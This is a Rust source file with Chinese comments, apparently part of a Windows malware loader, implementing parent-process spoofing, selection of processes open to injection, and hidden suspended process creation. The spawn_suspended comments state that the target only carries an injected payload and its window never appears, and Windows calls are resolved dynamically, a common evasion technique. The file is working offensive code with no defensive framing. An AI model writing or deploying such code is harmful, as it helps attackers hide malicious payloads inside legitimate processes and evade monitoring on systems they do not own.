//! 父进程伪造（PPID spoofing）

use crate::config;
use crate::sys;
use std::ffi::c_void;
use std::mem;
use std::ptr::null_mut;

fn wide(text: &str) -> Vec<u16> {
    text.encode_utf16().chain(std::iter::once(0)).collect()
}

/// 按进程名找 PID
pub fn find_process(name: &str) -> Option<u32> {
    find_all(name).into_iter().next()
}

/// 枚举所有同名进程，返回 PID 列表
pub fn find_all(name: &str) -> Vec<u32> {
    let mut result = Vec::new();
    let snapshot = unsafe { crate::dynapi::create_toolhelp32_snapshot()(sys::TH32CS_SNAPPROCESS, 0) };
    if snapshot.is_null() || snapshot as isize == -1 {
        return result;
    }
    let want = name.trim_end_matches('\0').to_lowercase();
    let mut entry: sys::ProcessEntry32W = unsafe { mem::zeroed() };
    entry.dw_size = mem::size_of::<sys::ProcessEntry32W>() as u32;
    if unsafe { crate::dynapi::process32_first_w()(snapshot, &mut entry) } != 0 {
        loop {
            let current = String::from_utf16_lossy(&entry.sz_exe_file)
                .trim_end_matches('\0')
                .to_lowercase();
            if current == want {
                result.push(entry.th32_process_id);
            }
            if unsafe { crate::dynapi::process32_next_w()(snapshot, &mut entry) } == 0 {
                break;
            }
        }
    }
    unsafe {
        let _ = crate::dynapi::close_handle()(snapshot);
    }
    result
}

/// attach 模式：在已运行的进程里按策略挑一个
pub fn pick_running(name: &str, strategy: &str) -> Option<u32> {
    // 过滤掉僵尸进程：进程主体已退出但内核对象还挂着（threads=0 handles=0），
    // 这种进程 OpenProcess(PROCESS_ALL_ACCESS) 会失败，注入一定会挂。
    let mut pids: Vec<u32> = find_all(name)
        .into_iter()
        .filter(|pid| is_injectable(*pid))
        .collect();

    if pids.is_empty() {
        return None;
    }
    if strategy == "first" || pids.len() == 1 {
        return Some(pids[0]);
    }

    // 取启动时间需要 OpenProcess + GetProcessTimes
    let mut picked: Option<(u32, u64)> = None;
    for pid in pids.drain(..) {
        let created = process_create_time(pid);
        let Some(created) = created else { continue };
        picked = match picked {
            None => Some((pid, created)),
            Some((_, best)) => {
                let better = if strategy == "newest" {
                    created > best
                } else {
                    created < best
                };
                if better {
                    Some((pid, created))
                } else {
                    picked
                }
            }
        };
    }
    picked.map(|(pid, _)| pid)
}

/// 判断进程是否还能被注入。
///
/// 僵尸进程（线程已全部退出、只剩内核对象）虽然还能列出，
/// 但 OpenProcess(PROCESS_ALL_ACCESS) 会失败，选它必然注入失败。
fn is_injectable(pid: u32) -> bool {
    // 1. 先看能不能拿到启动时间（QUERY_LIMITED_INFORMATION）
    if process_create_time(pid).is_none() {
        return false;
    }

    // 2. 关键：用注入时真正需要的权限试开一次
    let handle = unsafe { crate::dynapi::open_process()(sys::PROCESS_ALL_ACCESS, 0, pid) };
    if handle.is_null() || handle as isize == -1 {
        return false;
    }
    unsafe {
        let _ = crate::dynapi::close_handle()(handle);
    }

    // 3. 线程数为 0 的进程已经死了（进程主体退出，只是句柄没释放）
    thread_count(pid) > 0
}

/// 取进程线程数；拿不到时按 0 处理
fn thread_count(pid: u32) -> u32 {
    let snapshot = unsafe { crate::dynapi::create_toolhelp32_snapshot()(sys::TH32CS_SNAPTHREAD, 0) };
    if snapshot.is_null() || snapshot as isize == -1 {
        return 0;
    }
    let mut count = 0u32;
    let mut entry: sys::ThreadEntry32 = unsafe { mem::zeroed() };
    entry.dw_size = mem::size_of::<sys::ThreadEntry32>() as u32;
    if unsafe { crate::dynapi::thread32_first()(snapshot, &mut entry) } != 0 {
        loop {
            if entry.th32_owner_process_id == pid {
                count += 1;
            }
            if unsafe { crate::dynapi::thread32_next()(snapshot, &mut entry) } == 0 {
                break;
            }
        }
    }
    unsafe {
        let _ = crate::dynapi::close_handle()(snapshot);
    }
    count
}

fn process_create_time(pid: u32) -> Option<u64> {
    let handle = unsafe { crate::dynapi::open_process()(0x1000 /* QUERY_LIMITED_INFORMATION */, 0, pid) };
    if handle.is_null() || handle as isize == -1 {
        return None;
    }
    let mut creation = 0u64;
    let mut exit = 0u64;
    let mut kernel = 0u64;
    let mut user = 0u64;
    let ok = unsafe {
        crate::dynapi::get_process_times()(handle, &mut creation, &mut exit, &mut kernel, &mut user)
    };
    unsafe {
        let _ = crate::dynapi::close_handle()(handle);
    }
    if ok == 0 {
        None
    } else {
        Some(creation)
    }
}

/// 启动 target，父进程伪造可选。
///
/// 走 CreateProcessW 而不是 std::process::Command，因为需要
/// PROC_THREAD_ATTRIBUTE_PARENT_PROCESS 属性列表。
pub fn spawn(target: &str) -> Option<u32> {
    let (pid, h) = spawn_impl(target, config::PPID_SPOOF, false)?;
    if !h.is_null() {
        unsafe { let _ = crate::dynapi::close_handle()(h); }
    }
    Some(pid)
}

/// 不伪造父进程地启动
pub fn spawn_hidden(target: &str) -> Option<u32> {
    let (pid, h) = spawn_impl(target, false, false)?;
    if !h.is_null() {
        unsafe { let _ = crate::dynapi::close_handle()(h); }
    }
    Some(pid)
}

/// 以挂起方式启动，返回 (pid, 主线程句柄)。
///
/// 主线程停在入口，目标自身的初始化（包括建窗口）一行都没跑。
/// 拿到句柄后直接把载荷塞进它并放行，目标就只当载体，界面永远不会出现。
pub fn spawn_suspended(target: &str) -> Option<(u32, *mut c_void)> {
    spawn_impl(target, config::PPID_SPOOF, true)
}

/// 查询进程令牌的完整性级别 RID：0x1000 中 / 0x2000 高 / 0x3000 系统
fn process_integrity(process: *mut c_void) -> Option<u32> {
    unsafe {
        let mut token: *mut c_void = std::ptr::null_mut();
        if crate::dynapi::open_process_token()(process, sys::TOKEN_QUERY, &mut token) == 0 {
            return None;
        }
        let mut len = 0u32;
        crate::dynapi::get_token_information()(
            token,
            sys::TOKEN_INTEGRITY_LEVEL,
            std::ptr::null_mut(),
            0,
            &mut len,
        );
        if len == 0 {
            let _ = crate::dynapi::close_handle()(token);
            return None;
        }
        let mut buf = vec![0u8; len as usize];
        let ok = crate::dynapi::get_token_information()(
            token,
            sys::TOKEN_INTEGRITY_LEVEL,
            buf.as_mut_ptr() as *mut c_void,
            len,
            &mut len,
        );
        let _ = crate::dynapi::close_handle()(token);
        if ok == 0 {
            return None;
        }
        // TOKEN_MANDATORY_LABEL { SID_AND_ATTRIBUTES Label }
        // SID_AND_ATTRIBUTES { PSID Sid; DWORD Attributes; }  x64 下 Sid 在偏移 0
        let sid = *(buf.as_ptr() as *const *mut c_void);
        if sid.is_null() {
            return None;
        }
        let count_ptr = crate::dynapi::get_sid_sub_authority_count()(sid);
        if count_ptr.is_null() {
            return None;
        }
        let count = *count_ptr;
        if count == 0 {
            return None;
        }
        Some(*crate::dynapi::get_sid_sub_authority()(sid, (count - 1) as u32))
    }
}

fn spawn_impl(target: &str, spoof: bool, suspended: bool) -> Option<(u32, *mut c_void)> {
    // 只有在需要伪造父进程时才去解析、打开父进程
    // 只在需要伪造父进程时才去打开父进程。
    // 注意：任何一步失败都**回退到不伪造**，绝不让 spawn 直接失败——
    // 管理员环境下用 PROCESS_ALL_ACCESS 打开 explorer 常被拒绝，
    // 原来直接 return None 就会导致目标根本不启动（表现为没有 mstsc 进程）。
    let h_parent = if spoof {
        match find_process(config::PPID_PARENT) {
            Some(parent) => {
                let handle = unsafe {
                    crate::dynapi::open_process()(sys::PROCESS_ALL_ACCESS, 0, parent)
                };
                if handle.is_null() {
                    diag!(&format!(
                        "spawn: 打开父进程 {} 失败 err={}，回退到不伪造",
                        config::PPID_PARENT,
                        std::io::Error::last_os_error()
                    ));
                    None
                } else {
                    Some(handle)
                }
            }
            None => {
                diag!(&format!(
                    "spawn: 找不到父进程 {}，回退到不伪造",
                    config::PPID_PARENT
                ));
                None
            }
        }
    } else {
        None
    };

    // 伪造父进程（PROC_THREAD_ATTRIBUTE_PARENT_PROCESS）会让子进程使用
    // **被伪造父进程的令牌**。如果父进程完整性低于我们自己（典型：以管理员
    // 运行时伪造 explorer.exe，而 explorer 是中完整性），子进程会被降权。
    // 检测到这种情况就放弃伪造，让子进程继承我们自己的令牌。
    let h_parent = match h_parent {
        Some(handle) => {
            let ours = process_integrity(unsafe { crate::sys::GetCurrentProcess() });
            let theirs = process_integrity(handle);
            if let (Some(o), Some(t)) = (ours, theirs) {
                diag!(&format!(
                    "spawn: 完整性 当前={:#x} 父进程={:#x} 伪造={}",
                    o,
                    t,
                    t >= o
                ));
                if t < o {
                    diag!(&format!(
                        "spawn: 父进程完整性 {:#x} 低于当前 {:#x}，跳过伪造以免降权",
                        t, o
                    ));
                    unsafe {
                        let _ = crate::dynapi::close_handle()(handle);
                    }
                    None
                } else {
                    Some(handle)
                }
            } else {
                Some(handle)
            }
        }
        None => None,
    };

    unsafe {
        // 属性列表：只有伪造父进程时才需要
        // 注意：父进程句柄必须保持打开，直到 CreateProcessW 返回之后才能关闭，
        // 否则属性列表里存的是失效句柄，CreateProcessW 会报 ERROR_INVALID_HANDLE(6)
        let mut attributes: Vec<u64> = Vec::new();
        if let Some(parent_handle) = h_parent {
            let mut size = 0usize;
            crate::dynapi::initialize_proc_thread_attribute_list()(null_mut(), 1, 0, &mut size);
            // 必须是 8 字节对齐的缓冲区，用 u64 分配
            let words = (size + 7) / 8;
            attributes = vec![0u64; words];
            if crate::dynapi::initialize_proc_thread_attribute_list()(
                attributes.as_mut_ptr() as *mut c_void,
                1,
                0,
                &mut size,
            ) == 0
            {
                // 初始化失败也不终止：清空属性，回退到不伪造
                diag!(&format!("spawn: 属性列表初始化失败，回退到不伪造"));
                attributes.clear();
            }

            if !attributes.is_empty() {
                let mut parent_value = parent_handle;
                let upd = crate::dynapi::update_proc_thread_attribute()(
                    attributes.as_mut_ptr() as *mut c_void,
                    0,
                    sys::PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                    &mut parent_value as *mut _ as *mut c_void,
                    mem::size_of::<*mut c_void>(),
                    null_mut(),
                    null_mut(),
                );
                diag!(&format!(
                    "spawn: attr size={} words={} parent=0x{:X} update={} err={:?}",
                    size,
                    words,
                    parent_handle as usize,
                    upd,
                    std::io::Error::last_os_error()
                ));
                if upd == 0 {
                    crate::dynapi::delete_proc_thread_attribute_list()(
                        attributes.as_mut_ptr() as *mut c_void,
                    );
                    attributes.clear();
                }
            }
            // 不在这里 CloseHandle(parent_handle)——留到 CreateProcessW 之后
        }

        // STARTUPINFOEXW：cb 在首部，lpAttributeList 在 104 字节处
        // 用 u64 分配保证 8 字节对齐：STARTUPINFOEXW 里有指针字段，
        // 缓冲区不对齐会导致 CreateProcessW 读到错位的 lpAttributeList
        let mut startup = vec![0u64; sys::STARTUPINFOEXW_SIZE / 8];
        let startup_ptr = startup.as_mut_ptr() as *mut u8;
        // 没有属性列表时按普通 STARTUPINFO 的尺寸上报，否则 CreateProcessW
        // 会认为 cb 与实际结构不符而失败
        let cb = if attributes.is_empty() {
            sys::STARTUPINFO_SIZE
        } else {
            sys::STARTUPINFOEXW_SIZE
        };
        *(startup_ptr as *mut u32) = cb as u32;
        if !attributes.is_empty() {
            // 属性列表已初始化
            *(startup_ptr.add(sys::STARTUPINFOEXW_ATTRIBUTE_OFFSET)
                as *mut *mut c_void) = attributes.as_mut_ptr() as *mut c_void;
        }

        let mut command_line = wide(target);
        let mut pi: sys::ProcessInformation = mem::zeroed();
        let mut flags = sys::CREATE_NO_WINDOW;
        if !attributes.is_empty() {
            flags |= sys::EXTENDED_STARTUPINFO_PRESENT;
        }
        if suspended {
            flags |= sys::CREATE_SUSPENDED;
        }
        let mut ok = crate::dynapi::create_process_w()(
            std::ptr::null(),
            command_line.as_mut_ptr(),
            null_mut(),
            null_mut(),
            0,
            flags,
            null_mut(),
            std::ptr::null(),
            startup_ptr as *mut c_void,
            &mut pi,
        );

        // 带伪造父进程失败时，退回不伪造再试一次，保证目标一定能启动
        if ok == 0 && !attributes.is_empty() {
            diag!(&format!(
                "spawn: 带伪造父进程失败 err={}，回退不伪造重试",
                std::io::Error::last_os_error()
            ));
            *(startup_ptr.add(sys::STARTUPINFOEXW_ATTRIBUTE_OFFSET)
                as *mut *mut c_void) = null_mut();
            *(startup_ptr as *mut u32) = sys::STARTUPINFO_SIZE as u32;
            let mut flags2 = sys::CREATE_NO_WINDOW;
            if suspended {
                flags2 |= sys::CREATE_SUSPENDED;
            }
            pi = mem::zeroed();
            ok = crate::dynapi::create_process_w()(
                std::ptr::null(),
                command_line.as_mut_ptr(),
                null_mut(),
                null_mut(),
                0,
                flags2,
                null_mut(),
                std::ptr::null(),
                startup_ptr as *mut c_void,
                &mut pi,
            );
        }

        if !attributes.is_empty() { // 属性列表已初始化
            crate::dynapi::delete_proc_thread_attribute_list()(attributes.as_mut_ptr() as *mut c_void);
        }
        if let Some(parent_handle) = h_parent {
            let _ = crate::dynapi::close_handle()(parent_handle);
        }

        if ok == 0 {
            diag!(&format!(
                "spawn: CreateProcessW({}, spoof={}) 失败 err={}",
                target,
                spoof,
                std::io::Error::last_os_error()
            ));
            return None;
        }
        if suspended {
            // 主线程句柄留给注入调用方，用完再关
            Some((pi.dw_process_id, pi.h_thread))
        } else {
            if pi.h_thread != null_mut() {
                let _ = crate::dynapi::close_handle()(pi.h_thread);
            }
            Some((pi.dw_process_id, null_mut()))
        }
    }
}
